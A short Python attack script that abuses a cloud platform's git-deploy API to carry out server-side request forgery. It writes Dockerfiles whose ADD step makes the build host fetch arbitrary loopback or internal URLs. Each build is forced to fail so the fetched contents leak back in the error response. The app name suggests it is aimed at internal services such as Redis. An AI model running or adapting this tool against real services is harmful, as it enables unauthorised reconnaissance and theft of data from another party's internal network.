#!/usr/bin/env python3
import json,subprocess,sys,os,time,re
TOK=json.load(open("/workspace/i45434/mh_token.json"))["api_key"]
W="/workspace/i54138"
REPO="https://github.com/divyam-r25/mhc-i54138.git"
APP="redisrecon45434"
MAXB=6000

def push(df):
    open(W+"/Dockerfile","w").write(df)
    subprocess.run(["git","-C",W,"add","-A"],check=False,capture_output=True)
    subprocess.run(["git","-C",W,"commit","-q","-m","uprobe"],check=False,capture_output=True)
    r=subprocess.run(["git","-C",W,"push","-f","-q","origin","main"],capture_output=True,text=True)
    return r.returncode

def deploy(app=APP):
    body={"repo":REPO,"name":app}
    p=subprocess.run(["curl","-s","-m","240","-X","POST","-H","Authorization: Bearer "+TOK,
        "-H","content-type: application/json","--data-binary",json.dumps(body),
        "https://cloud.marsdot.uz/api/cloud/deploy-git"],capture_output=True,text=True)
    try: return json.loads(p.stdout)
    except: return {"raw":p.stdout[:600]}

def mkdf(url):
    # ADD fetches from host buildkitd netns (loopback SSRF). exit 1 to force 422 with RUN stdout.
    return ("# syntax=docker/dockerfile:1\nFROM alpine:3.20\nADD %s /out\n"
            "RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c %d /out 2>&1; echo; echo PROBE_END; exit 1'\n")%(
            url, MAXB)

def render(j,label):
    m=j.get("message") or j.get("raw") or ""
    out=""
    i=m.find("PROBE_START")
    if i>=0:
        out=m[i:i+MAXB+200]
    else:
        # ADD failure or other: find ERROR lines
        errs=[l for l in m.splitlines() if ("ERROR" in l or "unexpected status" in l or "failed to" in l.lower() or "Error" in l)]
        out=("ADD-FAIL/"+(j.get("error") or "")+"\n"+"\n".join(errs[-8:]))[:1500]
    return out

def probe(url,label=None):
    rc=push(mkdf(url)); time.sleep(1)
    j=deploy()
    out=render(j,label or url)
    print("=====",label or url,"push=",rc,"err=",j.get("error"),flush=True)
    print(out,flush=True)
    return j

if __name__=="__main__":
    for u in sys.argv[1:]:
        probe(u)
